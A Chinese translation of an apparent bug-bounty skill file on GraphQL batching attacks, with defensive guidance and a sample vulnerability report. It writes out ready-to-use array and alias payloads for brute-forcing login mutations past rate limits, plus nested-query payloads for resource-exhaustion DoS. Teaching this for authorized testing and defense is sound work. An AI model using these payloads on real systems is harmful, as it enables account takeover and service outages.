---
name: graphql-batching-attacks
title: GraphQL 批量查询攻击
description: 利用 GraphQL API 的架构特性来执行高效的暴力破解、凭证填充与拒绝服务（DoS）攻击。利用查询批处理（Query Batching）与别名注入（Alias injection），通过将数千个请求打包进单个 HTTP POST 请求来绕过速率限制。
platforms: [all]
severity_hint: 按实际影响评估（原难度：intermediate）
tags: [graphql, api-security, brute-force, rate-limit-bypass, bug-bounty, dos]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/api-security/graphql-batching-attacks/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# GraphQL 批量查询攻击

## 使用场景
- 在测试受标准、基于 IP 或基于令牌的速率限制（例如 Akamai、Cloudflare、AWS WAF）保护的 GraphQL 端点（`/graphql`）时。
- 在凭证填充或密码暴力破解场景中，API 强制限制为“每分钟 5 次登录尝试”。
- 通过强制发起数千个大型、并发的查询（前端代理会将其视为单个 Web 请求），严重冲击后端数据库的可用性（资源耗尽型 DOS）。


## 前置条件
- 来自漏洞赏金项目的授权范围与目标 URL
- 已安装 Burp Suite Professional（或 Community）并配置浏览器代理
- 熟悉 OWASP Top 10 与常见 Web 漏洞类别
- 用于模糊测试与枚举的 SecLists 字典

## 工作流程

### 阶段 1：理解标准速率限制约束 WAF

```json
// 概念：标准 REST API 每个动作需要一个 HTTP 请求：
// POST /api/login -> "Username: admin, Password: 1"（第 1 次尝试）
// POST /api/login -> "Username: admin, Password: 2"（第 2 次尝试）
//
// WAF 只是统计 HTTP 请求数量，并在第 5 次尝试时封锁该 IP 地址。

// GraphQL 则根本不同。它在单个 HTTP POST 信封中接受一个由完全不同的查询
// 组成的数组 []。WAF 将其计为“一个请求”。
```

### 阶段 2：基于数组的查询批处理（数组绕过）

```json
// 概念：向服务器同时传递一个包含多个不同操作请求的数组。

// 1. Payload：
[
  { "query": "mutation { login(username: \"administrator\", password: \"Password1\") { token } }" },
  { "query": "mutation { login(username: \"administrator\", password: \"Password2\") { token } }" },
  { "query": "mutation { login(username: \"administrator\", password: \"Password3\") { token } }" },
  ... // 在此处打包 5,000 次登录尝试
]

// 2. 执行：
// 发送一个包含该 JSON 数组的单个 HTTP POST 请求。
// GraphQL 解析器（例如 Apollo Server）会原生遍历该数组，执行
// 全部 5,000 次数据库登录校验，绕过 WAF 的每分钟 5 次限制。
```

### 阶段 3：基于别名的批处理（对象绕过）

```graphql
# 概念：或者，如果服务器禁用了数组批处理，可利用 GraphQL 的“别名”（Aliases）。
# 别名允许你在单个查询对象中多次请求完全相同的字段或 mutation，
# 只需为每次执行赋予唯一名称（alias1、alias2）。

# 1. Payload：
mutation MultiLogin {
  attempt1: login(username: "admin", password: "Password1!") { token }
  attempt2: login(username: "admin", password: "Password2!") { token }
  attempt3: login(username: "admin", password: "Password3!") { token }
  # 持续 10,000 行...
}

# 2. 执行：
# 只生成一个 HTTP POST。WAF 明确允许它。
# 应用的数据库立即被 10,000 次昂贵的密码哈希操作同步冲击。
```

### 阶段 4：资源耗尽（放大式 DoS）

```graphql
# 概念：我们打包 1,000 个高强度的数据检索查询（而不是简单的登录），
# 针对复杂关系，以瞬间击垮服务器。

# 1. Payload（别名批处理返回巨大的嵌套对象）：
query Exhaustion {
  a1: users(limit: 1000) { comments { post { author { name } } } }
  a2: users(limit: 1000) { comments { post { author { name } } } }
  a3: users(limit: 1000) { comments { post { author { name } } } }
  # 重复 500 次...
}

# 2. 结果：CPU 飙升到 100% 并崩溃，因为它试图在单个 HTTP 事务中解析 500,000 次嵌套数据库连接。
```

#### 决策点 🔀
```mermaid
flowchart TD
    A[发现 `/graphql` 端点] --> B{该端点是否实现登录或敏感查询？}
    B -->|是| C[发送查询数组 `[{},{}]`]
    C -->|服务器返回结果数组| D[存在数组批处理漏洞。自动化暴力破解！]
    C -->|服务器返回 400 Bad Request| E[服务器封禁数组。尝试别名查询注入]
    E --> F[发送组合别名 Payload `mutation { a1:.. a2:.. }`]
    F -->|返回包含所有别名的巨大 JSON| G[存在别名批处理漏洞。绕过速率限制/WAF！]
    F -->|服务器错误 / 超时| H[达成资源耗尽！可能存在 DoS 影响。]
```


## 🔵 蓝队检测与防御
- **原生禁用数组批处理**：如果你的应用并不明确需要批量操作（例如 Apollo Batch Http Link），请在服务器层面显式禁用数组解析（例如使用 `apollo-server-express` 配置规则）。如果客户端发送 `[{},{}]`，立即返回 400 HTTP 响应。
- **实施查询成本分析（复杂度限制）**：实施 `graphql-cost-analysis` 之类的框架。为 mutation（登录 = 10 分）与嵌套查询（获取关联作者 = 5 分）分配严格的数学分值。如果组合别名的累计复杂度超过严格阈值（例如最多 100 分），则整体拒绝该单个 HTTP POST 查询。
- **针对性的应用层速率限制**：将速率限制从边界 WAF（它只评估 HTTP 头/IP）转移到 GraphQL 解析器逻辑内部。应用代码必须同等地统计“每个用户名的尝试次数”，无论这些尝试是作为 100 个 HTTP 请求还是单个信封内的 100 个数组元素到达。

## 关键概念
| 概念 | 描述 |
|---------|-------------|
| GraphQL | 由 Facebook 开发的、高度灵活的 API 查询语言，优先通过单个单体端点（`/graphql`）向客户端精确提供其请求的数据 |
| 查询批处理（Query Batching） | 一种有意设计的架构特性，通过允许客户端将多个 GraphQL 操作打包进单个 HTTP 请求来减少网络往返 |
| 速率限制（Rate Limiting） | 人为限制来自某个 IP 或令牌的传入请求处理速度或数量的防御范式，用于防止暴力破解与拒绝服务 |
| 别名（Alias） | 在查询中直接重命名字段结果，以避免在使用不同变量多次请求同一功能端点时发生冲突 |

## 输出格式
```
漏洞赏金报告：通过 GraphQL 别名批处理绕过 WAF 校验
=====================================================================
漏洞：速率限制绕过 / 认证失效（OWASP API4:2023）
严重程度：高（CVSS 8.1）
目标：`https://api.corporate.com/graphql`

描述：
该应用的主登录 mutation 据称受基于 IP 的速率限制边界 Web 应用防火墙（WAF）保护，会在连续 5 次密码尝试失败后封锁用户。

然而，GraphQL 端点架构允许利用字段别名进行大规模查询批处理。通过将数千个唯一密码猜测动态堆叠进单个合成的 mutation payload，攻击者从根本上绕过了边界 HTTP 指标追踪器。

复现步骤：
1. 捕获一个发往 `/graphql` 端点的标准认证 POST 请求。
2. 使用通用脚本框架（或 Burp Suite Turbo Intruder）生成自定义 payload，插入 2,000 行不同的别名：
   `mutation Brute { p1: authenticate(user: "admin", pass: "123456") { token } ... p2000: authenticate(user: "admin", pass: "Pass123!") { token } }`
3. 执行该单个 HTTP Post 请求。
4. 服务器原生同步执行全部 2,000 次密码校验，而未触发 HTTP 429 Too Many Requests 边界封锁。
5. 由此产生的巨大 JSON 响应精确详细说明哪个别名（以及因此哪个密码）成功。

影响：
整个校验层（WAF/Cloudflare）形同虚设。面对针对所有注册用户的自动化凭证填充活动完全脆弱。
```


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- PortSwigger：[GraphQL Security (Bypassing rate limits)](https://portswigger.net/web-security/graphql#bypassing-rate-limiting-using-aliases)
- Apollo Server Security：[Security guidelines (Query Cost)](https://www.apollographql.com/docs/apollo-server/security/security/)
- Escape.tech：[GraphQL Batching Attacks Explained](https://escape.tech/blog/graphql-batching-attacks/)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/api-security/graphql-batching-attacks/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
